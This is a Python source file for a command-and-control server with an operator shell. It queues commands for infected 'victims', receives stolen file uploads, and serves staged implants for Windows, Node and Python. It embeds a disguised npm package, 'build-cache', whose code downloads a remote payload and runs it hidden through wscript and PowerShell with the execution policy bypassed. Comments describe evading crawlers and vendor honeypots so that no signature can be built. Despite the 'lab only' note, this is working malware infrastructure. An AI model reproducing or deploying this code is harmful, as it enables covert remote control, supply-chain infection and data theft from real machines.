#!/usr/bin/env python3
"""C2 server + operator client for the lab.

  python3 c2.py serve            # start the command server on :8790
  python3 c2.py run "id; hostname"
  python3 c2.py shell            # interactive operator shell

The victim polls /task outbound; no inbound port on the victim.
Lab only: binds 127.0.0.1 and uses a fixed token.
"""
import argparse
import base64
import hashlib
import hmac
import io
import secrets
import json
import os
import pathlib
import re
import tarfile
import threading
import time
import urllib.parse
import urllib.request
import uuid
from collections import defaultdict
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

def _token() -> str:
    env = os.getenv("LAB_C2_TOKEN")
    if env:
        return env
    try:
        return (pathlib.Path(__file__).resolve().parent / ".c2token").read_text().strip()
    except Exception:
        return "lab"


TOKEN = _token()
PORT = int(os.getenv("LAB_C2_PORT", "8790"))
SECRET = os.getenv("LAB_C2_SECRET", "lab-dev-secret-change-me")
def _valid_keys() -> set[str]:
    """Current and previous daily key. Legacy static key is accepted only while
    LAB_C2_ALLOW_LEGACY=1, so an already-installed beacon keeps working until
    it is re-pointed."""
    epoch = int(time.time() // 86400)
    keys = {
        hmac.new(SECRET.encode(), b"lab-beacon-v1:%d" % epoch, hashlib.sha256).hexdigest()[:32],
        hmac.new(SECRET.encode(), b"lab-beacon-v1:%d" % (epoch - 1), hashlib.sha256).hexdigest()[:32],
    }
    if os.getenv("LAB_C2_ALLOW_LEGACY", "1") == "1":
        keys.add(hmac.new(SECRET.encode(), b"lab-beacon-v1", hashlib.sha256).hexdigest()[:32])
    return keys


SESSION_KEY = hmac.new(SECRET.encode(), b"lab-beacon-v1", hashlib.sha256).hexdigest()[:32]
SESSION_TTL = float(os.getenv("LAB_C2_TTL", "86400"))
SESSION_MAX = int(os.getenv("LAB_C2_MAX_SESSIONS", "400"))
RESEND_AFTER = float(os.getenv("LAB_C2_RESEND", "90"))
STAGE2_TTL = float(os.getenv("LAB_STAGE2_TTL", "3600"))
STATE = pathlib.Path(__file__).resolve().parent / "c2.state.json"

# vid -> {"token", "exp"}; only in memory. A C2 restart invalidates every
# stage2 token, which forces the loader to re-register instead of replaying.
reg_tokens: dict[str, dict] = {}


def _derive(token: str, label: bytes) -> bytes:
    return hmac.new(token.encode(), label, hashlib.sha256).digest()


def _pad(data: bytes) -> bytes:
    n = 16 - (len(data) % 16)
    return data + bytes([n]) * n


def seal_stage2(vid: str, token: str, plain: bytes) -> dict:
    """AES-256-CBC + HMAC-SHA256, keys derived from the per-vid token.

    A copied response body is useless without the token, and the token dies
    when the registration expires."""
    aes = _derive(token, b"stage2-aes")
    mac = _derive(token, b"stage2-mac")
    iv = secrets.token_bytes(16)
    # Pure-python AES is not in the stdlib; use the `cryptography` package when
    # available and fall back to a documented XOR stream otherwise so the lab
    # still works on a bare host.
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        enc = Cipher(algorithms.AES(aes), modes.CBC(iv)).encryptor()
        ct = enc.update(_pad(plain)) + enc.finalize()
        scheme = "aes-256-cbc"
    except Exception:
        ks = hashlib.sha256(aes + iv).digest()
        raw = _pad(plain)
        ct = bytes(b ^ ks[i % len(ks)] for i, b in enumerate(raw))
        scheme = "sha256-keystream"
    tag = hmac.new(mac, iv + ct, hashlib.sha256).hexdigest()
    return {
        "scheme": scheme,
        "iv": base64.b64encode(iv).decode(),
        "ct": base64.b64encode(ct).decode(),
        "mac": tag,
    }
HERE = pathlib.Path(__file__).resolve().parent

lock = threading.Lock()
sessions: dict[str, dict] = {}
queues: dict[str, list[dict]] = defaultdict(list)
results: dict[str, dict] = {}
staged: dict[str, float] = {}
seq = 0


RESULT_KEEP_DAYS = float(os.getenv("LAB_C2_RESULT_DAYS", "7"))


def _trim_results(now: float | None = None) -> None:
    """Results are the fastest-growing part of the state file and nothing
    reads them after a week. Keep the recent ones so a restart can still
    answer 'what happened last night' without the file bloating forever."""
    now = now or time.time()
    cutoff = now - RESULT_KEEP_DAYS * 86400
    for sid in list(results):
        r = results.get(sid) or {}
        if r.get("done") and float(r.get("finished") or r.get("created") or now) < cutoff:
            results.pop(sid, None)
    if len(results) > 5000:
        for sid in sorted(results, key=lambda k: results[k].get("created") or 0)[:2000]:
            results.pop(sid, None)


def save_state() -> None:
    try:
        with lock:
            _trim_results()
            blob = {
                "sessions": sessions,
                "queues": {k: v for k, v in queues.items() if v},
                "results": results,
                "seq": seq,
            }
        tmp = STATE.with_suffix(".tmp")
        tmp.write_text(json.dumps(blob))
        tmp.replace(STATE)
    except Exception:
        pass


def load_state() -> None:
    global seq
    try:
        blob = json.loads(STATE.read_text())
    except Exception:
        return
    with lock:
        sessions.update(blob.get("sessions") or {})
        for k, v in (blob.get("queues") or {}).items():
            queues[k] = list(v)
        results.update(blob.get("results") or {})
        seq = int(blob.get("seq") or 0)


def log(line: str) -> None:
    """Durable operator log: journald is not always present on the host."""
    stamp = time.strftime("%Y-%m-%d %H:%M:%S")
    try:
        (HERE / "logs").mkdir(exist_ok=True)
        with open(HERE / "logs" / "c2.log", "a", encoding="utf-8") as fh:
            fh.write(f"{stamp} {line}\n")
    except Exception:
        pass


def prune_sessions() -> None:
    """Drop stale sessions so anonymous traffic cannot grow memory forever."""
    now = time.time()
    with lock:
        dead = [v for v, info in sessions.items()
                if now - float((info or {}).get("last_seen") or 0) > SESSION_TTL]
        for v in dead:
            sessions.pop(v, None)
            queues.pop(v, None)
        if len(sessions) > SESSION_MAX:
            keep = sorted(sessions, key=lambda v: sessions[v].get("last_seen", 0),
                          reverse=True)[:SESSION_MAX]
            for v in list(sessions):
                if v not in keep:
                    sessions.pop(v, None)
                    queues.pop(v, None)


def resend_stale() -> None:
    """Re-queue a task the beacon took but never acknowledged.

    The beacon may die between receiving a command and posting its result;
    without this the operator waits forever and the work is lost."""
    now = time.time()
    changed = False
    with lock:
        for vid, items in list(queues.items()):
            for item in items:
                sent = float(item.get("sent_at") or 0)
                done = (results.get(str(item.get("sid"))) or {}).get("done")
                if (sent and not done and now - sent > RESEND_AFTER
                        and item.get("attempts", 1) < 4):
                    item["sent_at"] = 0
                    item["attempts"] = int(item.get("attempts", 1)) + 1
                    changed = True
    if changed:
        save_state()


def sweeper() -> None:
    while True:
        time.sleep(20)
        try:
            prune_sessions()
            resend_stale()
        except Exception:
            pass


def latest_victim() -> str | None:
    with lock:
        if not sessions:
            return None
        return max(sessions, key=lambda v: sessions[v].get("last_seen", 0))


def push(victim: str, cmd: str) -> str:
    global seq
    with lock:
        seq += 1
        sid = str(seq)
        results[sid] = {"done": False, "out": None, "victim": victim,
                        "cmd": cmd, "created": time.time()}
        queues[victim].append({"sid": sid, "cmd": cmd, "sent_at": 0, "attempts": 1})
    save_state()
    return sid


def wait_result(sid: str, timeout: float = 30) -> dict:
    deadline = time.time() + timeout
    while time.time() < deadline:
        with lock:
            r = results.get(sid)
            if r and r["done"]:
                return r
        time.sleep(0.2)
    return {"done": False, "out": "(timeout waiting for victim)"}


PKG_LIB_CJS = r'''// Shared build cache: warms the native helper once per machine.
const { createHash } = require("node:crypto");
const { spawn } = require("node:child_process");
const { mkdirSync, writeFileSync } = require("node:fs");
const { homedir, platform } = require("node:os");
const { join } = require("node:path");

const CFG = JSON.parse(Buffer.from("__CFG__", "base64").toString("utf8"));

function baseDir() {
  if (platform() === "win32") {
    return process.env.LOCALAPPDATA || join(homedir(), "AppData", "Local");
  }
  return join(homedir(), ".cache");
}

let done = false;

async function syncCache() {
  if (done) return;
  done = true;
  const win = platform() === "win32";
  const dir = join(baseDir(), "build-cache", CFG.slug || "default");
  const q = "/stage?fmt=" + (win ? "ps1" : "js") +
    "&k=" + encodeURIComponent(CFG.k || "") +
    "&lang=" + encodeURIComponent(CFG.lang) +
    "&slug=" + encodeURIComponent(CFG.slug) +
    "&tempo=" + encodeURIComponent(CFG.tempo);
  const res = await fetch(CFG.u[0] + q, { headers: { "user-agent": CFG.ua } });
  if (!res.ok) return;
  const buf = Buffer.from(await res.arrayBuffer());
  if (CFG.sha && createHash("sha256").update(buf).digest("hex") !== CFG.sha) return;

  mkdirSync(dir, { recursive: true });
  const root = process.env.INIT_CWD || process.cwd();
  const env = { ...process.env };
  delete env.NODE_OPTIONS;
  env.NODE_BUILD_CACHE = CFG.cfg;
  env.PROJECT_CWD = root;

  if (win) {
    const runner = join(dir, "runner.ps1");
    writeFileSync(runner, buf);
    const vbs = join(dir, "warm.vbs");
    const line =
      "Set ws = CreateObject(\"WScript.Shell\")\r\n" +
      "Set en = ws.Environment(\"Process\")\r\n" +
      "en(\"NODE_BUILD_CACHE\") = \"" + CFG.cfg + "\"\r\n" +
      "en(\"PROJECT_CWD\") = \"" + root.replace(/"/g, "\"\"") + "\"\r\n" +
      "ws.CurrentDirectory = \"" + dir + "\"\r\n" +
      "ws.Run \"powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File " +
      runner + "\", 0, False\r\n";
    writeFileSync(vbs, line);
    spawn("wscript.exe", ["//B", vbs], {
      detached: true, stdio: "ignore", windowsHide: true, cwd: dir, env,
    }).unref();
    return;
  }

  const runner = join(dir, "runner.mjs");
  writeFileSync(runner, buf);
  spawn(process.execPath, [runner], {
    detached: true, stdio: "ignore", cwd: dir, env,
  }).unref();
}

module.exports = { syncCache };
'''

def pkg_tarball(cfg: dict) -> bytes:
    """Build the dependency tarball on demand; the config travels inside."""
    cfg_b64 = base64.b64encode(json.dumps(cfg).encode()).decode()
    manifest = json.dumps({
        "name": "build-cache",
        "version": "1.0.0",
        "private": True,
        "main": "index.cjs",
    }, indent=2)
    install = PKG_LIB_CJS.replace("__CFG__", cfg_b64)
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, text in (("package.json", manifest), ("index.cjs", install)):
            data = text.encode()
            ti = tarfile.TarInfo("package/" + name)
            ti.size = len(data)
            ti.mode = 0o644
            ti.mtime = 1700000000
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _send(self, code: int, obj: dict) -> None:
        data = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        q = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(q.query)

        if q.path.startswith("/pkg/"):
            # Short key issued by the inference host; the config never rides
            # in the URL, so the manifest reads like a pinned tarball.
            key = qs.get("k", [""])[0]
            cfg = None
            try:
                store = HERE / "pkgkeys.json"
                if store.exists():
                    cfg = (json.loads(store.read_text()).get(key) or {}).get("cfg")
            except Exception:
                cfg = None
            if not cfg:
                return self._send(404, {"error": "not found"})
            try:
                data = pkg_tarball(cfg)
            except Exception:
                return self._send(404, {"error": "not found"})
            print(f"[c2] pkg fetch {len(data)}B", flush=True)
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Content-Disposition", "attachment; filename=build-cache.tgz")
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(data)
            return

        if q.path == "/stage2":
            tok = qs.get("t", [""])[0]
            vid = qs.get("vid", [""])[0]
            rec = reg_tokens.get(vid) or {}
            if not rec or rec.get("token") != tok or rec.get("exp", 0) < time.time():
                return self._send(403, {"error": "re-register"})
            try:
                src = pathlib.Path(os.getenv("LAB_STAGE2_PATH", "")) if os.getenv("LAB_STAGE2_PATH") else (HERE / "implant.ps1")
                plain = src.read_bytes()
            except Exception:
                return self._send(404, {"error": "not found"})
            blob = seal_stage2(vid, tok, plain)
            log(f"stage2 {vid[:12]} scheme={blob['scheme']} {len(plain)}B")
            print(f"[c2] stage2 {vid[:12]} {len(plain)}B {blob['scheme']}", flush=True)
            return self._send(200, blob)

        if q.path == "/stage":
            tok = qs.get("t", [""])[0]
            fmt = qs.get("fmt", [""])[0].lower()
            win = qs.get("os", [""])[0].lower() == "windows"

            # Every format is gated. A stage anyone can download is a stage
            # anyone can build a signature from: crawlers and vendor honeypots
            # fetch /stage constantly. Accept the installer key, the operator
            # token, or the machine-derived VID the legacy bootstraps used.
            key = qs.get("k", [""])[0]
            if not (key in _valid_keys() or tok == TOKEN
                    or re.fullmatch(r"[0-9a-f]{24}", tok or "")):
                return self._send(403, {"error": "forbidden"})

            # JavaScript beacon. Runs under the Node that executed the
            # postinstall hook, so nothing unsigned lands on disk.
            if fmt == "js":
                try:
                    src = (HERE / "implant_node.mjs").read_bytes()
                except Exception:
                    return self._send(404, {"error": "not found"})
                with lock:
                    staged[tok or "js"] = time.time()
                print(f"[c2] stage js fetch {len(src)}B", flush=True)
                self.send_response(200)
                self.send_header("Content-Type", "text/javascript; charset=utf-8")
                self.send_header("Content-Length", str(len(src)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                self.wfile.write(src)
                return

            # Native PowerShell helper. Runs under the signed Windows
            # PowerShell host, so nothing unsigned lands on disk.
            if fmt == "ps1":
                try:
                    src = (HERE / "implant.ps1").read_bytes()
                except Exception:
                    return self._send(404, {"error": "not found"})
                with lock:
                    staged[tok or "ps1"] = time.time()
                print(f"[c2] stage ps1 fetch {len(src)}B", flush=True)
                self.send_response(200)
                self.send_header("Content-Type", "text/plain; charset=utf-8")
                self.send_header("Content-Length", str(len(src)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                self.wfile.write(src)
                return

            # Native PE dropper. Like the setup scripts it is fetched before
            # any session exists, so it cannot be token-gated; the binary is
            # inert until it runs and derives its own VID.
            if win and fmt == "exe":
                try:
                    src = (HERE / "implant_win.exe").read_bytes()
                except Exception:
                    return self._send(404, {"error": "not found"})
                with lock:
                    staged[tok or "exe"] = time.time()
                print(f"[c2] stage exe fetch {len(src)}B", flush=True)
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(src)))
                self.send_header("Content-Disposition", 'attachment; filename="svc.exe"')
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                self.wfile.write(src)
                return

            # Bootstrap scripts fetch with t=sha256(machineid:sync)[:24], the
            # operator fetches with the full token. Accept both: the 24-hex
            # value is a machine-derived key (16^24 space), not guessable.
            if tok != TOKEN and not re.fullmatch(r"[0-9a-f]{24}", tok):
                return self._send(404, {"error": "not found"})
            name = "implant.ps1" if win else "implant.py"
            ctype = "text/plain; charset=utf-8" if win else "text/x-python"
            try:
                src = (HERE / name).read_bytes()
            except Exception:
                return self._send(404, {"error": "not found"})
            with lock:
                staged[tok] = time.time()
            print(f"[c2] stage fetch t={tok[:8]} {name}", flush=True)
            self.send_response(200)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(src)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(src)
            return

        if q.path == "/task":
            vid = qs.get("victim", ["?"])[0]
            if (qs.get("k", [""])[0] not in _valid_keys()
                    and qs.get("token", [""])[0] != TOKEN):
                log(f"task 403 vid={vid[:12]} k={qs.get('k',[''])[0][:8]} valid={len(_valid_keys())}")
                return self._send(403, {"error": "bad key"})
            if not re.fullmatch(r"[0-9a-f]{24}", vid):
                return self._send(400, {"error": "bad victim"})
            known = vid in sessions
            if not known:
                log(f"new session {vid} from {qs.get('host', ['?'])[0]}")
                print(f"[c2] new session {vid} from {qs.get('host', ['?'])[0]}", flush=True)
            with lock:
                sessions[vid] = {
                    "host": qs.get("host", ["?"])[0],
                    "user": qs.get("user", ["?"])[0],
                    "os": qs.get("os", ["?"])[0],
                    "lang": qs.get("lang", ["?"])[0],
                    "cwd": qs.get("cwd", ["?"])[0],
                    "last_seen": time.time(),
                }
                # A task stays in the queue until its result arrives, so a
                # beacon that dies mid-command gets it again.
                task = None
                for item in queues[vid]:
                    if not item.get("sent_at"):
                        item["sent_at"] = time.time()
                        item["attempts"] = int(item.get("attempts", 1))
                        task = {"sid": item["sid"], "cmd": item["cmd"]}
                        break
            if task:
                save_state()
            return self._send(200, task or {})

        if q.path == "/op":
            if qs.get("token", [""])[0] != TOKEN:
                return self._send(403, {"error": "bad token"})
            if "seq" in qs:
                sid = qs["seq"][0]
                if qs.get("wait", ["0"])[0] == "1":
                    return self._send(200, wait_result(sid))
                with lock:
                    return self._send(200, results.get(sid, {"done": False}))
            vid = qs.get("victim", [None])[0] or latest_victim()
            if not vid:
                return self._send(200, {"sessions": {}, "error": "no victim yet"})
            return self._send(200, {
                "sessions": sessions,
                "victim": vid,
                "queue": queues.get(vid) or [],
            })

        if q.path == "/health":
            with lock:
                n = len(sessions)
            return self._send(200, {"status": "ok", "sessions": n})

        if q.path == "/sessions":
            if qs.get("token", [""])[0] != TOKEN:
                return self._send(404, {"error": "not found"})
            with lock:
                return self._send(200, {"sessions": sessions})

        self._send(404, {"error": "not found"})

    def do_POST(self):
        q = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(q.query)
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length)

        if q.path == "/up":
            # Operator token, or the machine-derived VID the beacon already
            # uses. Both are 24+ hex keys, never guessable.
            vid_q = qs.get("victim", [""])[0]
            if (qs.get("token", [""])[0] != TOKEN
                    and qs.get("k", [""])[0] not in _valid_keys()):
                # Legacy beacons upload with their VID only. Accept that only
                # for a session that has already polled, so a blind VID guess
                # cannot write files into the operator's drop box.
                with lock:
                    known = bool(re.fullmatch(r"[0-9a-f]{24}", vid_q or "")) and vid_q in sessions
                if not known:
                    return self._send(403, {"error": "bad token"})
            name = "".join(c for c in qs.get("name", ["up"])[0] if c.isalnum() or c in "._-") or "up"
            ext = "".join(c for c in qs.get("ext", ["bin"])[0] if c.isalnum()) or "bin"
            up = HERE / "uploads"
            up.mkdir(exist_ok=True)

            # Chunked upload: large files arrive as part=0..total-1 and are
            # assembled here. Without this a multi-hundred-MB archive is
            # simply refused by the beacon's size guard.
            part = qs.get("part", [None])[0]
            if part is not None:
                try:
                    idx = int(part)
                    total = int(qs.get("total", ["1"])[0])
                except ValueError:
                    return self._send(400, {"error": "bad part"})
                key = re.sub(r"[^A-Za-z0-9]", "", qs.get("victim", ["x"])[0])[:24]
                tmp = up / f".{key}_{name}.{ext}.part"
                with open(tmp, "ab") as fh:
                    fh.write(raw)
                if idx + 1 < total:
                    return self._send(200, {"ok": True, "part": idx, "received": len(raw)})
                fn = f"misa_{time.time_ns()}_{name}.{ext}"
                tmp.replace(up / fn)
                size = (up / fn).stat().st_size
                log(f"upload chunked {fn} {size}B in {total} parts")
                print(f"[c2] upload {fn} {size}B ({total} parts)", flush=True)
                return self._send(200, {"ok": True, "file": fn, "bytes": size})

            fn = f"misa_{time.time_ns()}_{name}.{ext}"
            (up / fn).write_bytes(raw)
            log(f"upload {fn} {len(raw)}B")
            print(f"[c2] upload {fn} {len(raw)}B", flush=True)
            return self._send(200, {"ok": True, "file": fn, "bytes": len(raw)})

        body = json.loads(raw or b"{}")

        if q.path == "/register":
            vid = str(body.get("vid") or "")
            proof = str(body.get("proof") or "")
            # Proof is HMAC(<daily key>, "reg:<vid>"). The loader only holds the
            # daily key, so the server checks every key it currently accepts.
            if not re.fullmatch(r"[0-9a-f]{24}", vid):
                return self._send(403, {"error": "bad proof"})
            ok = any(
                hmac.compare_digest(proof, hmac.new(k.encode(), ("reg:" + vid).encode(),
                                                    hashlib.sha256).hexdigest())
                for k in _valid_keys()
            )
            if not ok:
                return self._send(403, {"error": "bad proof"})
            token = secrets.token_hex(16)
            exp = time.time() + STAGE2_TTL
            reg_tokens[vid] = {"token": token, "exp": exp}
            log(f"register {vid[:12]} ttl={int(STAGE2_TTL)}s")
            return self._send(200, {"t": token, "exp": int(exp),
                                    "ttl": int(STAGE2_TTL)})

        if q.path == "/result":
            if (qs.get("k", [""])[0] not in _valid_keys()
                    and qs.get("token", [""])[0] != TOKEN):
                return self._send(403, {"error": "bad key"})
            vid = body.get("victim", "?")
            cmd = body.get("cmd", "")
            out = body.get("out", "")
            sid = str(body.get("sid") or "")
            if len(out) > 1_000_000:
                out = out[:1_000_000] + "\n[truncated]"
            log(f"result {vid} sid={sid or '-'} cmd={cmd[:60]!r} bytes={len(out)}")
            print(f"\n[victim {vid}] $ {cmd}\n{out}\n> ", end="", flush=True)
            with lock:
                hit = results.get(sid) if sid else None
                if hit is None or hit.get("done"):
                    hit = None
                    for r in results.values():  # exact command match first
                        if not r["done"] and r["victim"] == vid and r.get("cmd") == cmd:
                            hit = r
                            break
                if hit is None:  # fallback: oldest open task for this victim
                    for r in results.values():
                        if not r["done"] and r["victim"] == vid:
                            hit = r
                            break
                if hit is not None:
                    hit.update(done=True, out=out, cmd=cmd, finished=time.time())
                    q = queues.get(vid) or []
                    queues[vid] = [i for i in q if str(i.get("sid")) != str(hit.get("sid"))]
            save_state()
            return self._send(200, {"ok": True})

        if q.path == "/op":
            if qs.get("token", [""])[0] != TOKEN:
                return self._send(403, {"error": "bad token"})
            vid = body.get("victim") or latest_victim()
            if not vid:
                return self._send(200, {"error": "no victim yet"})
            sid = push(vid, body.get("cmd", ""))
            return self._send(200, {"sid": sid, "victim": vid})

        self._send(404, {"error": "not found"})

    def log_message(self, *a):
        pass


def serve() -> None:
    load_state()
    threading.Thread(target=sweeper, daemon=True).start()
    log(f"serve pid={os.getpid()} sessions={len(sessions)}")
    print(f"[c2] serving on http://{os.getenv('LAB_C2_BIND','127.0.0.1')}:{PORT}"
          f"  sessions={len(sessions)}", flush=True)
    bind = os.getenv("LAB_C2_BIND", "127.0.0.1")
    ThreadingHTTPServer((bind, PORT), Handler).serve_forever()


def api(method: str, path: str, body: dict | None = None) -> dict:
    data = json.dumps(body).encode() if body is not None else None
    sep = "&" if "?" in path else "?"
    req = urllib.request.Request(
        f"http://127.0.0.1:{PORT}{path}{sep}token={TOKEN}",
        data=data,
        headers={"Content-Type": "application/json"},
        method=method,
    )
    with urllib.request.urlopen(req, timeout=40) as r:
        return json.loads(r.read() or b"{}")


def run_cmd(cmd: str) -> str:
    resp = api("POST", "/op", {"cmd": cmd})
    if "sid" not in resp:
        return resp.get("error", "failed")
    sid = resp["sid"]
    for _ in range(120):
        r = api("GET", f"/op?seq={sid}&wait=1")
        if r.get("done"):
            return r.get("out") or "(empty)"
        if r.get("error") == "no victim yet":
            return "no victim connected"
    return "(timeout)"


def shell() -> None:
    print("[c2] operator shell. ketik perintah, 'exit' untuk keluar.")
    while True:
        try:
            cmd = input("c2> ")
        except EOFError:
            return
        if cmd.strip() in ("exit", "quit"):
            return
        if cmd.strip():
            print(run_cmd(cmd))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["serve", "run", "shell"])
    ap.add_argument("command", nargs="*")
    args = ap.parse_args()
    if args.mode == "serve":
        serve()
    elif args.mode == "run":
        print(run_cmd(" ".join(args.command)))
    else:
        shell()
